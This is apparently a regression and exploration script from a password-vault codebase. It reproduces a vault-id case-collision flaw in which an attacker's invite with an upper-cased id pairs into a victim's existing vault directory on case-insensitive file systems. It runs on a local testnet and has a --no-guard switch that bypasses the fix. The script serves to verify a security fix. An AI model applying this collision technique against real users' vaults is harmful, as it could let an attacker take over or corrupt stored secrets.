// An invite whose vault id differs only in case from a vault this device
// holds gets past lib-vault's collision check (exact ===) and, on a
// case-insensitive file system, pairs into the existing vault's storage dir.
// vault-core's pairActiveVault now refuses the id before any store opens.
//
// Mirrors the pinned code:
//   lib-vault  src/api/pairActiveVault.js:27-32  (exact-match check)
//   vault-core src/worklet/appDeps.js pairActiveVault (vault id check, then
//              path vault/<inviteVaultId>)
//   vault-core src/worklet/pearpassPairer.js:30-56 (Corestore + Autopass.pair)
// Only change: hyperdht testnet bootstrap instead of the public DHT.
//
// Usage: node scripts/explore/vault-id-case.cjs <storageRoot> [--no-guard]
const fs = require('fs')
const path = require('path')

const Autopass = require('autopass')
const Corestore = require('corestore')
const createTestnet = require('hyperdht/testnet')

const { isValidVaultId } = require('../../src/worklet/utils/inviteVaultId.js')

const root = process.argv[2]
const VICTIM_ID = 'aabbccddeeff00112233445566778899'
const INVITE_ID = VICTIM_ID.toUpperCase()

const withTimeout = (p, ms, what) =>
  Promise.race([
    p,
    new Promise((_, rej) =>
      setTimeout(() => rej(new Error(what + ' timed out')), ms)
    )
  ])

;(async () => {
  const testnet = await createTestnet(3)
  const bootstrap = testnet.bootstrap

  // Victim's existing vault, as vault-core lays it out.
  const victimDir = path.join(root, 'vault', VICTIM_ID)
  fs.mkdirSync(path.join(victimDir, 'db'), { recursive: true })
  let store = new Corestore(victimDir)
  let pass = new Autopass(store, { bootstrap, replicate: false })
  await pass.ready()
  const victimBaseKey = pass.base.key.toString('hex')
  await pass.add('secret', 'victim data')
  await pass.close()
  console.log('victim vault', VICTIM_ID, 'base', victimBaseKey.slice(0, 16))

  // lib-vault's guard: catalog holds VICTIM_ID; invite says INVITE_ID.
  const catalog = [{ id: VICTIM_ID }]
  const refused = catalog.some((v) => v.id === INVITE_ID)
  console.log('lib-vault collision check refuses invite:', refused)

  // Attacker's vault and invite.
  const aStore = new Corestore(path.join(root, '..', 'attacker'))
  const attacker = new Autopass(aStore, { bootstrap })
  await attacker.ready()
  const invite = await attacker.createInvite()
  attacker.on('update', () => {})
  const attackerBaseKey = attacker.base.key.toString('hex')
  console.log('attacker base', attackerBaseKey.slice(0, 16))

  // vault-core pairActiveVault: vault id check, then
  // pairInstance(buildPath(`vault/${INVITE_ID}`))
  const guard = !process.argv.includes('--no-guard')
  const coreRefuses = guard && !isValidVaultId(INVITE_ID)
  console.log('vault-core refuses invite vault id:', coreRefuses)
  if (!coreRefuses) {
    const pairDir = path.join(root, 'vault', INVITE_ID)
    console.log(
      'pair dir',
      pairDir,
      'exists before pairing:',
      fs.existsSync(pairDir)
    )
    store = new Corestore(pairDir)
    const pair = Autopass.pair(store, invite, { bootstrap })
    let paired
    try {
      paired = await withTimeout(pair.finished(), 30000, 'pairing')
      await paired.ready()
      console.log(
        'paired into base',
        paired.base.key.toString('hex').slice(0, 16)
      )
      await paired.close()
    } catch (err) {
      console.log('pairing result:', err.message)
      await pair.close().catch(() => {})
    }
    await store.close().catch(() => {})
  }

  console.log('vault dir entries:', fs.readdirSync(path.join(root, 'vault')))

  // Victim later reopens its own vault (vault-core initInstance, no key).
  store = new Corestore(victimDir)
  pass = new Autopass(store, { bootstrap, replicate: false })
  try {
    await withTimeout(pass.ready(), 15000, 'reopen')
    const reopened = pass.base.key.toString('hex')
    console.log(
      'reopened',
      VICTIM_ID,
      'base',
      reopened.slice(0, 16),
      reopened === victimBaseKey
        ? '(victim vault)'
        : reopened === attackerBaseKey
          ? '(ATTACKER vault)'
          : '(other)'
    )
    const secret = await withTimeout(pass.get('secret'), 5000, 'get')
    console.log('victim record readable:', secret)
  } catch (err) {
    console.log('reopen failed:', err.message)
  }
  await pass.close().catch(() => {})
  await attacker.close()
  await testnet.destroy()
  process.exit(0)
})().catch((err) => {
  console.error(err)
  process.exit(1)
})
